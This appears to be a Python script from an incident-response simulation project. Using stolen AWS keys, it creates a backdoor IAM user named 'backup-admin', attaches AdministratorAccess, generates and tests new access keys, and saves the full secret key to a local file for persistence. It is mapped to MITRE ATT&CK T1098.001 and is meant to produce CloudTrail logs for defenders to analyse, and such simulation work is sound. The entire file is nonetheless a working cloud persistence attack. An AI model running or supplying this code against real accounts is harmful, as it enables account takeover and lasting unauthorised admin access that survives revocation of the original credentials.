#!/usr/bin/env python3
"""
Privilege Escalation Script - Phase 2 of Simulated Attack
----------------------------------------------------------
Simulates attacker creating backdoor IAM user for persistence.

MITRE ATT&CK:
- T1098.001: Additional Cloud Credentials
- T1136.003: Create Account - Cloud Account

Author: Imam (IR Simulation Project)
Date: 2026-02-11
"""

import boto3
import json
from datetime import datetime, timezone
from botocore.exceptions import ClientError
import time

class AttackerPrivilegeEscalation:
    def __init__(self, access_key, secret_key, region='us-east-1'):
        """Initialize attacker session with compromised credentials."""
        self.session = boto3.Session(
            aws_access_key_id=access_key,
            aws_secret_access_key=secret_key,
            region_name=region
        )
        self.region = region
        self.actions = []
        
    def log_action(self, action, details, success=True):
        """Log attacker actions."""
        entry = {
            'timestamp': datetime.now(timezone.utc).isoformat(),
            'action': action,
            'success': success,
            'details': details
        }
        self.actions.append(entry)
        
        status = "✓" if success else "✗"
        print(f"[{status}] {action}: {details}")
        
    def create_backdoor_user(self):
        """Create persistent backdoor IAM user."""
        print("\n" + "="*60)
        print("PHASE 1: Creating Backdoor IAM User")
        print("="*60)
        
        iam = self.session.client('iam')
        backdoor_username = 'backup-admin'
        
        try:
            # Create the backdoor user (WITHOUT tags to avoid permission issue)
            response = iam.create_user(
                UserName=backdoor_username
            )
            
            self.log_action(
                'CreateUser',
                f"Created backdoor user: {backdoor_username}"
            )
            
            self.backdoor_user = backdoor_username
            time.sleep(2)
            
            return True
            
        except ClientError as e:
            error_code = e.response['Error']['Code']
            
            if error_code == 'EntityAlreadyExists':
                self.log_action(
                    'CreateUser',
                    f"User {backdoor_username} already exists - using existing user",
                    success=True
                )
                self.backdoor_user = backdoor_username
                return True
            else:
                self.log_action('CreateUser', str(e), success=False)
                return False
                
    def attach_admin_policy(self):
        """Attach AdministratorAccess policy to backdoor user."""
        print("\n" + "="*60)
        print("PHASE 2: Escalating Privileges")
        print("="*60)
        
        iam = self.session.client('iam')
        admin_policy_arn = 'arn:aws:iam::aws:policy/AdministratorAccess'
        
        try:
            iam.attach_user_policy(
                UserName=self.backdoor_user,
                PolicyArn=admin_policy_arn
            )
            
            self.log_action(
                'AttachUserPolicy',
                f"Attached AdministratorAccess to {self.backdoor_user}"
            )
            
            print(f"    ⚠️  {self.backdoor_user} now has FULL admin access!")
            time.sleep(2)
            
            return True
            
        except ClientError as e:
            self.log_action('AttachUserPolicy', str(e), success=False)
            return False
            
    def create_access_keys(self):
        """Generate access keys for backdoor user."""
        print("\n" + "="*60)
        print("PHASE 3: Generating Persistent Credentials")
        print("="*60)
        
        iam = self.session.client('iam')
        
        try:
            response = iam.create_access_key(
                UserName=self.backdoor_user
            )
            
            access_key = response['AccessKey']
            
            self.backdoor_access_key = access_key['AccessKeyId']
            self.backdoor_secret_key = access_key['SecretAccessKey']
            
            self.log_action(
                'CreateAccessKey',
                f"Generated access keys for {self.backdoor_user}"
            )
            
            print(f"\n    🔑 Backdoor Credentials:")
            print(f"    Access Key: {self.backdoor_access_key}")
            print(f"    Secret Key: {self.backdoor_secret_key[:20]}...")
            print(f"\n    ⚠️  Attacker now has persistent admin access!")
            
            time.sleep(2)
            
            return True
            
        except ClientError as e:
            error_code = e.response['Error']['Code']
            
            if error_code == 'LimitExceeded':
                # User already has 2 keys (max allowed)
                self.log_action(
                    'CreateAccessKey',
                    f"Key limit reached for {self.backdoor_user}",
                    success=False
                )
                return False
            else:
                self.log_action('CreateAccessKey', str(e), success=False)
                return False
                
    def test_backdoor_access(self):
        """Verify backdoor credentials work."""
        print("\n" + "="*60)
        print("PHASE 4: Testing Backdoor Access")
        print("="*60)
        
        if not hasattr(self, 'backdoor_access_key'):
            print("[!] No backdoor credentials available to test")
            return False
            
        try:
            # Create session with backdoor credentials
            backdoor_session = boto3.Session(
                aws_access_key_id=self.backdoor_access_key,
                aws_secret_access_key=self.backdoor_secret_key,
                region_name=self.region
            )
            
            sts = backdoor_session.client('sts')
            identity = sts.get_caller_identity()
            
            self.log_action(
                'GetCallerIdentity',
                f"Verified backdoor access as: {identity['Arn']}"
            )
            
            print(f"    ✓ Backdoor working - identity: {identity['Arn']}")
            
            # Test admin privileges - list all users
            iam = backdoor_session.client('iam')
            users = iam.list_users()
            
            self.log_action(
                'ListUsers',
                f"Backdoor can see {len(users['Users'])} users - admin access confirmed"
            )
            
            print(f"    ✓ Admin privileges confirmed")
            
            return True
            
        except ClientError as e:
            self.log_action('BackdoorTest', str(e), success=False)
            return False
            
    def save_backdoor_credentials(self):
        """Save backdoor credentials for persistence."""
        if not hasattr(self, 'backdoor_access_key'):
            print("[!] No backdoor credentials to save")
            return
            
        credentials = {
            'backdoor_created': datetime.now(timezone.utc).isoformat(),
            'username': self.backdoor_user,
            'access_key_id': self.backdoor_access_key,
            'secret_access_key': self.backdoor_secret_key,
            'policy': 'AdministratorAccess',
            'note': 'Persistent admin access maintained even if original credentials revoked'
        }
        
        output_file = 'attack-simulation/backdoor-credentials.json'
        with open(output_file, 'w') as f:
            json.dump(credentials, f, indent=2)
            
        print(f"\n    💾 Backdoor credentials saved to: {output_file}")
        
    def save_escalation_report(self):
        """Save privilege escalation report."""
        report = {
            'escalation_timestamp': datetime.now(timezone.utc).isoformat(),
            'backdoor_user': getattr(self, 'backdoor_user', None),
            'total_actions': len(self.actions),
            'persistence_achieved': hasattr(self, 'backdoor_access_key'),
            'actions': self.actions
        }
        
        output_file = 'attack-simulation/privilege-escalation-report.json'
        with open(output_file, 'w') as f:
            json.dump(report, f, indent=2)
            
        print("\n" + "="*60)
        print("✓ Privilege Escalation Complete!")
        print(f"✓ Report saved to: {output_file}")
        print(f"✓ Total API calls made: {len(self.actions)}")
        print(f"✓ Persistence: {'ACHIEVED' if report['persistence_achieved'] else 'FAILED'}")
        print("="*60)
        
def main():
    print("""
    ╔════════════════════════════════════════════════════════════╗
    ║      SIMULATED ATTACK - PRIVILEGE ESCALATION PHASE         ║
    ║                                                            ║
    ║  This script simulates an attacker creating a backdoor    ║
    ║  IAM user with admin privileges for persistent access.    ║
    ║                                                            ║
    ║  MITRE ATT&CK: T1098.001 - Additional Cloud Credentials   ║
    ║                                                            ║
    ║  All activity is logged to CloudTrail for IR analysis.    ║
    ╚════════════════════════════════════════════════════════════╝
    """)
    
    # Load compromised credentials
    print("[*] Loading compromised credentials...")
    
    creds = {}
    with open('attack-simulation/compromised-credentials.txt', 'r') as f:
        for line in f:
            if '=' in line and not line.startswith('#'):
                key, value = line.strip().split('=', 1)
                creds[key] = value
                
    access_key = creds['AWS_ACCESS_KEY_ID']
    secret_key = creds['AWS_SECRET_ACCESS_KEY']
    
    print(f"[*] Using access key: {access_key[:10]}...")
    print("[*] Beginning privilege escalation...\n")
    
    # Initialize attacker
    attacker = AttackerPrivilegeEscalation(access_key, secret_key)
    
    # Execute privilege escalation
    try:
        success = True
        
        # Create backdoor user
        if not attacker.create_backdoor_user():
            success = False
            print("\n[!] Failed to create backdoor user - continuing anyway...")
            
        # Attach admin policy
        if success and not attacker.attach_admin_policy():
            success = False
            print("\n[!] Failed to attach admin policy - continuing anyway...")
            
        # Generate access keys
        if success and not attacker.create_access_keys():
            print("\n[!] Failed to create access keys - continuing anyway...")
            
        # Test backdoor
        if hasattr(attacker, 'backdoor_access_key'):
            attacker.test_backdoor_access()
            attacker.save_backdoor_credentials()
            
        # Save report
        attacker.save_escalation_report()
        
        print("\n[*] Backdoor established - attacker has persistent admin access")
        print("[*] Original credentials can now be revoked without losing access")
        
    except KeyboardInterrupt:
        print("\n[!] Privilege escalation interrupted by user")
    except Exception as e:
        print(f"\n[!] Error during privilege escalation: {e}")
        import traceback
        traceback.print_exc()
        
if __name__ == "__main__":
    main()
